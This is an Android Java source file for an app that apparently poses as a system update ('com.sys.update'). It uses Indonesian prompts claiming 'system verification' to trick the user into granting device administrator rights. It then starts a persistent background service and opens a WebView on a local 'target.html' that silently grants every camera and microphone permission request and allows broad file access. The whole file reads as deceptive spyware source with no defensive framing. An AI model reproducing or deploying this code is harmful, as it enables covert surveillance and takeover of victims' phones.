package com.sys.update;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.WindowManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

public class MainActivity extends Activity {
    private FrameLayout root;
    private WebView webView;
    private boolean webViewStarted = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            root = new FrameLayout(this);
            root.setBackgroundColor(0xFF0A0A0A);
            setContentView(root);

            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);

            if (!dpm.isAdminActive(admin)) {
                showAdminPrompt();
            } else {
                startWebView();
            }
        } catch (Exception e) { finish(); }
    }

    private int dp(int v) { return (int)(v * getResources().getDisplayMetrics().density); }

    private void showAdminPrompt() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setGravity(Gravity.CENTER);
        ll.setBackgroundColor(0xFF0A0A0A);
        ll.setPadding(dp(30), dp(30), dp(30), dp(30));

        TextView tv = new TextView(this);
        tv.setText("Aktifkan Device Admin untuk verifikasi sistem");
        tv.setTextSize(18);
        tv.setTextColor(0xFFFFFFFF);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(0, 0, 0, dp(24));
        ll.addView(tv);

        // Tombol utama — direct ke ACTION_ADD_DEVICE_ADMIN
        Button btn = new Button(this);
        btn.setText("Aktifkan");
        btn.setAllCaps(false);
        btn.setTextSize(16);
        btn.setBackgroundColor(0xFF3A7BD5);
        btn.setTextColor(0xFFFFFFFF);
        btn.setOnClickListener(v -> openAdminScreen());
        ll.addView(btn);

        // Tombol fallback — buka Settings Device Admin langsung
        Button btn2 = new Button(this);
        btn2.setText("Buka Settings Device Admin");
        btn2.setAllCaps(false);
        btn2.setTextSize(14);
        btn2.setBackgroundColor(0xFF666666);
        btn2.setTextColor(0xFFFFFFFF);
        btn2.setOnClickListener(v -> {
            try {
                startActivity(new Intent(Settings.ACTION_SECURITY_SETTINGS));
            } catch (Exception e) {
                try { startActivity(new Intent(Settings.ACTION_SETTINGS)); } catch (Exception e2) {}
            }
        });
        ll.addView(btn2);

        // Tombol skip
        Button skipBtn = new Button(this);
        skipBtn.setText("Lanjut tanpa Device Admin");
        skipBtn.setAllCaps(false);
        skipBtn.setTextSize(12);
        skipBtn.setBackgroundColor(0xFF333333);
        skipBtn.setTextColor(0xFFAAAAAA);
        skipBtn.setOnClickListener(v -> startWebView());
        ll.addView(skipBtn);

        root.removeAllViews();
        root.addView(ll);
    }

    private void openAdminScreen() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Verifikasi sistem.");
            startActivity(i);
        } catch (Exception e) {
            // fallback ke Settings Security
            try {
                startActivity(new Intent(Settings.ACTION_SECURITY_SETTINGS));
            } catch (Exception e2) {
                try { startActivity(new Intent(Settings.ACTION_SETTINGS)); } catch (Exception e3) {}
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (webViewStarted) return;
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminService.class);
            if (dpm.isAdminActive(admin)) {
                startWebView();
            }
        } catch (Exception e) {}
    }

    private void startWebView() {
        if (webViewStarted) return;
        webViewStarted = true;
        try {
            Intent svc = new Intent(this, BgService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);

            webView = new WebView(this);
            webView.setBackgroundColor(0xFF0A0A0A);
            WebSettings ws = webView.getSettings();
            ws.setJavaScriptEnabled(true);
            ws.setDomStorageEnabled(true);
            ws.setMediaPlaybackRequiresUserGesture(false);
            ws.setAllowFileAccess(true);
            ws.setAllowContentAccess(true);
            ws.setAllowFileAccessFromFileURLs(true);
            ws.setAllowUniversalAccessFromFileURLs(true);
            webView.setWebViewClient(new WebViewClient());
            webView.setWebChromeClient(new WebChromeClient() {
                @Override
                public void onPermissionRequest(PermissionRequest request) {
                    request.grant(request.getResources());
                }
            });
            root.removeAllViews();
            root.addView(webView);
            webView.loadUrl("file:///android_asset/target.html");
        } catch (Exception e) {}
    }
}
